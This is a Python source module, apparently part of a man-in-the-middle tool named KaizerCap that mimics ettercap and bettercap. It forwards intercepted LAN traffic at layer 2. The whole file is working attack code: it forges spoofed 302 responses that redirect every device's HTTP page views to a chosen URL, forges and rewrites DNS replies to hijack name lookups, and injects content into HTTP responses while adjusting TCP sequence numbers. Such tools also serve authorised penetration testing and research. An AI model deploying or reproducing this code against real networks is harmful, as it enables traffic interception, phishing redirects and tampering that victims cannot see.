"""Layer-2 forwarding for the MITM path.

Ettercap forwards at layer 3 and lets the kernel route. That needs
``ip_forward=1`` and, on Windows, a registry change plus a service restart.
KaizerCap instead rewrites the destination MAC and retransmits, which works on
any OS without touching the kernel - the same trick bettercap's packet queue
uses. Kernel forwarding is still available as an option.

The forwarder is also where traffic gets shaped: DNS hijack, HTTP injection and
TCP sequence repair all happen on the forwarding path, before the frame leaves
the card.
"""

from __future__ import annotations

import threading
import time
from dataclasses import dataclass, field
from typing import Any, Callable

from .. import util
from . import wire
from .events import EventBus, K
from .rewrite import DnsRules, HttpRules, StreamAdjuster, process_response

_HTTP_METHODS = (b"GET ", b"POST ", b"HEAD ", b"PUT ", b"PATCH ", b"DELETE ",
                 b"OPTIONS ")


@dataclass
class ForwardStats:
    seen: int = 0
    forwarded: int = 0
    dropped: int = 0
    modified: int = 0
    ttl_exceeded: int = 0
    dns_hijacked: int = 0
    http_injected: int = 0
    http_redirected: int = 0
    no_route: int = 0
    errors: int = 0


class L2Forwarder:
    def __init__(self, iface_key: str, our_ip: str, our_mac: str,
                 sender: util.PacketSender, bus: EventBus | None = None,
                 our_ips: list[str] | None = None,
                 gateway_ip: str = "", gateway_mac: str = "",
                 cidr: str = ""):
        self.iface_key = iface_key
        self.our_ip = our_ip
        self.our_mac = util.mac_norm(our_mac)
        try:
            self.our_mac_b = wire.mac_to_bytes(self.our_mac)
        except Exception:
            self.our_mac_b = b"\x00" * 6
        self.our_ips = set(our_ips or ([our_ip] if our_ip else []))
        self._v6_cache: dict[str, str] = {}
        self.sender = sender
        self.bus = bus
        self.gateway_ip = gateway_ip
        self.gateway_mac = util.mac_norm(gateway_mac)
        self.cidr = cidr

        self.enabled = True
        self.stats = ForwardStats()
        self.dns = DnsRules()
        self.http = HttpRules()
        self.adjuster = StreamAdjuster()

        self._mac_cache: dict[str, str] = {}
        self._pending: set[str] = set()
        self._lock = threading.RLock()
        self._resolver_stop = threading.Event()
        self._resolver = threading.Thread(target=self._resolve_loop, name="mac-resolver", daemon=True)
        self._resolver.start()
        self._dns_log: Callable[[str, str, str | None], None] | None = None

        # HTTP redirect: every cleartext page view is answered with a 302 to
        # one URL. No per-device setup - the URL is the only input.
        self.redirect_url = ""
        self.redirect_host = ""
        self.redirect_hits = 0
        self._redirect_flows: dict[tuple, float] = {}

    # -- configuration ---------------------------------------------------- #
    def set_dns_logger(self, fn: Callable[[str, str, str | None], None]) -> None:
        self._dns_log = fn

    def prime_mac(self, ip: str, mac: str) -> None:
        mac = util.mac_norm(mac)
        if util.is_valid_ipv4(ip) and mac and mac != "00:00:00:00:00:00":
            with self._lock:
                self._mac_cache[ip] = mac

    def prime_from_table(self, table: Any) -> None:
        try:
            for h in table.all():
                if h.mac:
                    self.prime_mac(h.ip, h.mac)
                    if ":" in (h.ip or ""):
                        self.prime_v6(h.ip, h.mac)
        except Exception:
            pass

    def prime_v6(self, ip6: str, mac: str) -> None:
        """Cache an IPv6 -> MAC neighbour mapping (learned from traffic)."""
        mac = util.mac_norm(mac)
        if ip6 and mac and mac != "00:00:00:00:00:00":
            with self._lock:
                self._v6_cache[ip6.split("%", 1)[0]] = mac

    def stop(self) -> None:
        self._resolver_stop.set()

    # -- HTTP redirect ---------------------------------------------------- #
    def set_redirect(self, url: str) -> tuple[bool, str]:
        """Arm or clear the single-URL redirect applied to every device."""
        from urllib.parse import urlsplit

        url = (url or "").strip()
        if not url:
            self.redirect_url = ""
            self.redirect_host = ""
            self._redirect_flows.clear()
            return True, "redirect cleared"
        if not url.lower().startswith(("http://", "https://")):
            url = "http://" + url
        try:
            parts = urlsplit(url)
            host = (parts.hostname or "").lower()
        except Exception:
            return False, "that is not a valid URL"
        if parts.scheme not in ("http", "https") or not host:
            return False, "enter a full URL such as http://example.com"
        self.redirect_url = url
        self.redirect_host = host
        self._redirect_flows.clear()
        return True, f"every device will be redirected to {url}"

    def redirect_summary(self) -> dict[str, Any]:
        with self._lock:
            return {
                "active": bool(self.redirect_url),
                "url": self.redirect_url,
                "host": self.redirect_host,
                "hits": self.redirect_hits,
            }

    def _flow_blocked(self, flow: tuple) -> bool:
        now = time.time()
        with self._lock:
            expiry = self._redirect_flows.get(flow)
            if not expiry:
                return False
            if expiry < now:
                self._redirect_flows.pop(flow, None)
                return False
            return True

    @staticmethod
    def _request_host(payload: bytes) -> str:
        try:
            head = payload[:4096].decode("latin-1", "replace")
        except Exception:
            return ""
        for line in head.split("\r\n")[1:]:
            if not line:
                break
            key, _, value = line.partition(":")
            if key.strip().lower() == "host":
                return value.strip().split(":")[0].lower()
        return ""

    @staticmethod
    def _is_navigation(payload: bytes) -> bool:
        """Only page loads are redirected, so the target page's assets load.

        A redirect that also catches their CSS, JS and API calls would send the
        browser in circles; browsers label top-level navigation with
        ``Sec-Fetch-Dest: document`` and HTML in ``Accept``.
        """
        try:
            head = payload[:2048].decode("latin-1", "replace").lower()
        except Exception:
            return False
        if "sec-fetch-dest: document" in head:
            return True
        if "sec-fetch-dest:" in head:
            return False
        return "accept:" not in head or "text/html" in head

    def _send_redirect(self, pkt: Any, src_ip: str, dst_ip: str) -> bool:
        """Forge a 302 from the server so the client never reaches it."""
        try:
            from scapy.layers.l2 import Ether
            from scapy.layers.inet import IP, TCP
            from scapy.packet import Raw

            eth, tcp = pkt[Ether], pkt[TCP]
            payload = bytes(pkt[Raw].load) if Raw in pkt else b""
            target = self.redirect_url
            html = (
                "<!doctype html><meta charset=utf-8>"
                f'<meta http-equiv="refresh" content="0; url={target}">'
                f'<title>Redirecting</title><p>Redirecting to <a href="{target}">{target}</a>'
            ).encode("latin-1", "replace")
            body = (
                b"HTTP/1.1 302 Found\r\n"
                b"Location: " + target.encode("latin-1", "replace") + b"\r\n"
                b"Content-Type: text/html; charset=utf-8\r\n"
                b"Cache-Control: no-store, no-cache, must-revalidate\r\n"
                b"Pragma: no-cache\r\n"
                b"Connection: close\r\n"
                b"Content-Length: " + str(len(html)).encode() + b"\r\n\r\n" + html
            )
            resp = (
                Ether(src=self.our_mac, dst=eth.src) /
                IP(src=dst_ip, dst=src_ip, ttl=64) /
                TCP(sport=int(tcp.dport), dport=int(tcp.sport),
                    seq=int(tcp.ack),
                    ack=(int(tcp.seq) + len(payload)) & 0xFFFFFFFF,
                    flags="PA", window=64240) /
                Raw(load=body)
            )
            for layer in (resp[IP], resp[TCP]):
                for field in ("len", "chksum"):
                    try:
                        delattr(layer, field)
                    except Exception:
                        pass
        except Exception:
            return False

        if not self.sender.send(resp):
            return False

        self.redirect_hits += 1
        expiry = time.time() + 12.0
        with self._lock:
            self._redirect_flows[(src_ip, int(tcp.sport), dst_ip, int(tcp.dport))] = expiry
            self._redirect_flows[(dst_ip, int(tcp.dport), src_ip, int(tcp.sport))] = expiry
        if self.bus:
            self.bus.log(f"HTTP redirect {src_ip} -> {target}", "warn")
        return True

    # -- MAC resolution --------------------------------------------------- #
    def _resolve_loop(self) -> None:
        while not self._resolver_stop.is_set():
            with self._lock:
                pending = list(self._pending)
                self._pending.clear()
            if not pending:
                self._resolver_stop.wait(0.25)
                continue
            try:
                from . import netinfo
                resolved = netinfo.mac_for_ip_multi(pending, self.iface_key, timeout=1.2)
                with self._lock:
                    self._mac_cache.update({ip: util.mac_norm(m) for ip, m in resolved.items() if m})
            except Exception:
                pass
            self._resolver_stop.wait(0.05)

    def next_hop_mac(self, dst_ip: str) -> str | None:
        with self._lock:
            hit = self._mac_cache.get(dst_ip)
            if hit:
                return hit
        # outside the local subnet -> gateway
        if self.gateway_ip and self.cidr and not self._in_subnet(dst_ip):
            if self.gateway_mac:
                return self.gateway_mac
            with self._lock:
                self._pending.add(self.gateway_ip)
            return None
        with self._lock:
            if dst_ip not in self._pending:
                self._pending.add(dst_ip)
        return None

    def _in_subnet(self, ip: str) -> bool:
        try:
            import ipaddress
            return ipaddress.ip_address(ip) in ipaddress.ip_network(self.cidr, strict=False)
        except Exception:
            return True

    # -- main entry ------------------------------------------------------- #
    def handle(self, pkt: Any) -> str:
        """Forward one captured frame. Called from the capture thread."""
        if not self.enabled:
            return "ignored"
        try:
            from scapy.layers.l2 import Ether
            from scapy.layers.inet import IP, TCP, UDP, ICMP
        except Exception:
            return "ignored"

        self.stats.seen += 1

        if Ether not in pkt:
            return "ignored"
        eth = pkt[Ether]
        dst_mac = util.mac_norm(eth.dst)
        src_mac = util.mac_norm(eth.src)

        # frames not addressed to us are none of our business
        if dst_mac != self.our_mac:
            return "ignored"
        # our own transmissions must never re-enter the loop
        if src_mac == self.our_mac:
            return "ignored"
        try:
            from scapy.layers.inet6 import IPv6
        except Exception:
            IPv6 = None

        is_v6 = False
        if IP in pkt:
            ip = pkt[IP]
        elif IPv6 is not None and IPv6 in pkt:
            ip = pkt[IPv6]
            is_v6 = True
        else:
            return "ignored"

        src_ip = str(ip.src).split("%", 1)[0]
        dst_ip = str(ip.dst).split("%", 1)[0]

        # traffic that terminates on this machine is not forwarded
        if dst_ip in self.our_ips or dst_ip == "::1" or dst_ip.startswith("127."):
            return "ignored"
        if is_v6:
            if dst_ip.lower().startswith("ff") or dst_ip == "::":
                return "ignored"
            # Learn the sender's neighbour entry from every forwarded IPv6
            # frame; return traffic is addressed from this cache.
            if src_ip and src_mac:
                self.prime_v6(src_ip, src_mac)
        elif dst_ip == "255.255.255.255" or dst_ip.startswith(("224.", "239.")):
            return "ignored"

        modified = False

        # ---- automatic HTTP redirect ------------------------------------ #
        # With one URL set in the UI, every device that reaches us is pushed
        # there on its next page view. Only page loads are rewritten; the
        # target page's own assets and API calls pass through untouched.
        if TCP in pkt and self.redirect_url and not is_v6:
            from scapy.packet import Raw

            tcp = pkt[TCP]
            sport, dport = int(tcp.sport), int(tcp.dport)
            fwd = (src_ip, sport, dst_ip, dport)
            rev = (dst_ip, dport, src_ip, sport)
            if self._flow_blocked(fwd) or self._flow_blocked(rev):
                self.stats.dropped += 1
                return "dropped"
            if dport in (80, 8080, 8000) and Raw in pkt:
                payload = bytes(pkt[Raw].load)
                if any(payload.startswith(m) for m in _HTTP_METHODS):
                    host = self._request_host(payload)
                    if host and host == self.redirect_host:
                        pass  # already at the destination - load it normally
                    elif self._is_navigation(payload) and self._send_redirect(
                            pkt, src_ip, dst_ip):
                        self.stats.http_redirected += 1
                        self.stats.dropped += 1
                        return "dropped"

        # ---- DNS control ------------------------------------------------
        if UDP in pkt:
            udp = pkt[UDP]
            if 53 in (int(udp.sport), int(udp.dport)):
                action, replacement = self._handle_dns(pkt, src_ip, dst_ip, udp)
                if action == "dropped":
                    self.stats.dropped += 1
                    return "dropped"
                if replacement is not None:
                    pkt = replacement
                    ip = pkt[IPv6] if is_v6 else pkt[IP]
                    dst_ip = str(ip.dst).split("%", 1)[0]
                    modified = True

        # ---- resolve next hop ------------------------------------------
        nxt = self.next_hop_mac6(dst_ip) if is_v6 else self.next_hop_mac(dst_ip)
        if not nxt:
            self.stats.no_route += 1
            return "pending"

        # ---- Hop Limit / TTL -------------------------------------------
        hops = int(getattr(ip, "hlim", 64) if is_v6 else getattr(ip, "ttl", 64))
        if hops <= 1:
            self.stats.ttl_exceeded += 1
            # ICMPv4 TTL-exceeded only makes sense for IPv4; silently dropping
            # an expired IPv6 frame is correct enough (a router would send
            # ICMPv6 Time Exceeded, which we do not forge here).
            if not is_v6:
                self._send_ttl_exceeded(pkt)
            self.stats.dropped += 1
            return "dropped"

        # ---- HTTP injection -------------------------------------------
        if TCP in pkt and self.http.enabled:
            tcp = pkt[TCP]
            sport, dport = int(tcp.sport), int(tcp.dport)
            if 80 in (sport, dport) or 8080 in (sport, dport) or 8000 in (sport, dport):
                if self._http_rewrite(pkt, src_ip, sport, dst_ip, dport):
                    modified = True

        # ---- rewrite and send -----------------------------------------
        try:
            tcp_layer = pkt[TCP] if TCP in pkt else None
            if tcp_layer is not None:
                self.adjuster.adjust(tcp_layer, src_ip, int(tcp_layer.sport), dst_ip, int(tcp_layer.dport))
            if is_v6:
                ip.hlim = hops - 1
            else:
                ip.ttl = hops - 1
                for f in ("chksum",):
                    try:
                        delattr(ip, f)
                    except Exception:
                        pass
            if TCP in pkt:
                try:
                    delattr(pkt[TCP], "chksum")
                except Exception:
                    pass
            elif UDP in pkt:
                try:
                    delattr(pkt[UDP], "chksum")
                    delattr(pkt[UDP], "len")
                except Exception:
                    pass
            eth.src = self.our_mac
            eth.dst = nxt
            if self.sender.send(pkt):
                self.stats.forwarded += 1
                if modified:
                    self.stats.modified += 1
                return "modified" if modified else "forwarded"
            self.stats.errors += 1
            return "error"
        except Exception:
            self.stats.errors += 1
            return "error"

    # -- native fast path ------------------------------------------------- #
    def handle_raw(self, f: wire.Frame) -> str:
        """Forward a pre-parsed frame without materialising it through scapy.

        Called only for frames that :func:`wire.needs_scapy` classified as
        plain forwarding, so no DNS/HTTP/ARP handling is required here. The
        rewrite is done in place (MAC swap, TTL/HopLimit decrement, IPv4
        header checksum) and transmitted as raw bytes.
        """
        if not self.enabled:
            return "ignored"
        if f is None or f.l3 not in ("ipv4", "ipv6"):
            return "ignored"

        self.stats.seen += 1

        if f.dst_mac != self.our_mac_b:
            return "ignored"
        if f.src_mac == self.our_mac_b:
            return "ignored"

        src_ip = f.src
        dst_ip = f.dst

        if f.l3 == "ipv4":
            if dst_ip in self.our_ips or dst_ip.startswith("127."):
                return "ignored"
            if dst_ip == "255.255.255.255" or dst_ip.startswith(("224.", "239.")):
                return "ignored"
            nxt = self.next_hop_mac(dst_ip)
        else:
            # Learn the sender's neighbour entry from every IPv6 frame; this
            # is how return traffic gets addressed without an NDP cache API.
            if src_ip and f.src_mac_s:
                self.prime_v6(src_ip, f.src_mac_s)
            if dst_ip in self.our_ips:
                return "ignored"
            if dst_ip.startswith("ff") or dst_ip == "::":
                return "ignored"
            nxt = self.next_hop_mac6(dst_ip)

        if not nxt:
            self.stats.no_route += 1
            return "pending"

        try:
            nxt_b = wire.mac_to_bytes(nxt)
        except Exception:
            self.stats.errors += 1
            return "error"

        out = wire.forward_bytes(f.raw, self.our_mac_b, nxt_b)
        if out is None:
            self.stats.ttl_exceeded += 1
            self.stats.dropped += 1
            return "dropped"

        if self.sender.send_raw(out):
            self.stats.forwarded += 1
            return "forwarded"
        self.stats.errors += 1
        return "error"

    def next_hop_mac6(self, dst_ip: str) -> str | None:
        """Resolve the next-hop MAC for an IPv6 destination.

        Link-local and on-link destinations must already be in the learned
        neighbour cache; everything else goes to the router (whose MAC is the
        same hardware as the IPv4 gateway on a dual-stack LAN).
        """
        with self._lock:
            hit = self._v6_cache.get(dst_ip)
            if hit:
                return hit
        try:
            import ipaddress
            addr = ipaddress.ip_address(dst_ip)
        except ValueError:
            return None
        if addr.is_link_local or addr.is_multicast:
            return None
        return self.gateway_mac or None

    # -- DNS -------------------------------------------------------------- #
    def _handle_dns(self, pkt: Any, src_ip: str, dst_ip: str, udp: Any) -> tuple[str, Any | None]:
        from scapy.layers.dns import DNS
        if DNS not in pkt:
            return "forward", None
        try:
            dns = pkt[DNS]
        except Exception:
            return "forward", None

        # client -> resolver query
        if int(udp.dport) == 53 and int(dns.qr) == 0:
            names = self.dns.question_names(pkt)
            qname = names[0] if names else ""
            target = self.dns.match(qname) if qname else None
            if self._dns_log:
                try:
                    self._dns_log(qname, src_ip, target)
                except Exception:
                    pass
            if target:
                reply = self.dns.build_reply(pkt, target)
                if reply is not None and self.sender.send(reply):
                    self.stats.dns_hijacked += 1
                    self.dns.note_hit(qname)
                    if self.bus:
                        self.bus.log(f"DNS hijack {qname} -> {target} for {src_ip}", "warn")
                    if self.dns.mode == "hijack":
                        return "dropped", None
            return "forward", None

        # resolver -> client response: substitute our answers
        if int(udp.sport) == 53 and int(dns.qr) == 1:
            if self.dns.has_rules():
                replacement = self.dns.rebuild_response(pkt)
                if replacement is not None:
                    self.stats.dns_hijacked += 1
                    return "forward", replacement
            return "forward", None
        return "forward", None

    # -- HTTP ------------------------------------------------------------- #
    def _http_rewrite(self, pkt: Any, src_ip: str, sport: int, dst_ip: str, dport: int) -> bool:
        from scapy.layers.inet import TCP, IP
        from scapy.packet import Raw
        if Raw not in pkt:
            return False
        tcp = pkt[TCP]
        try:
            payload = bytes(pkt[Raw].load)
        except Exception:
            return False
        result = process_response(payload, self.http)
        if result is None:
            return False
        new_payload, info = result
        if not info.get("changed"):
            return False
        delta = len(new_payload) - len(payload)
        try:
            pkt[Raw].load = new_payload
            # length fields and checksums are rebuilt by the caller
            for layer in (pkt[IP], tcp):
                for f in ("len", "chksum"):
                    try:
                        delattr(layer, f)
                    except Exception:
                        pass
            if delta:
                self.adjuster.add(src_ip, sport, dst_ip, dport, delta)
            self.stats.http_injected += 1
            if self.bus:
                self.bus.log(f"HTTP injected into {src_ip}:{sport}->{dst_ip}:{dport} "
                             f"({delta:+d} bytes)", "warn")
            return True
        except Exception:
            return False

    # -- ICMP ------------------------------------------------------------- #
    def _send_ttl_exceeded(self, pkt: Any) -> None:
        try:
            from scapy.layers.l2 import Ether
            from scapy.layers.inet import IP, ICMP
            ip = pkt[IP]
            icmp = (Ether(src=self.our_mac, dst=util.mac_norm(pkt["Ether"].src)) /
                    IP(src=self.our_ip or ip.dst, dst=ip.src) /
                    ICMP(type=11, code=0) /
                    ip)
            self.sender.send(icmp)
        except Exception:
            pass

    # -- introspection ---------------------------------------------------- #
    def describe(self) -> dict[str, Any]:
        return {
            "enabled": self.enabled,
            "stats": self.stats.__dict__,
            "dns_rules": len(self.dns.snapshot()),
            "dns_mode": self.dns.mode,
            "http_enabled": self.http.enabled,
            "mac_cache": len(self._mac_cache),
            "redirect": self.redirect_summary(),
        }
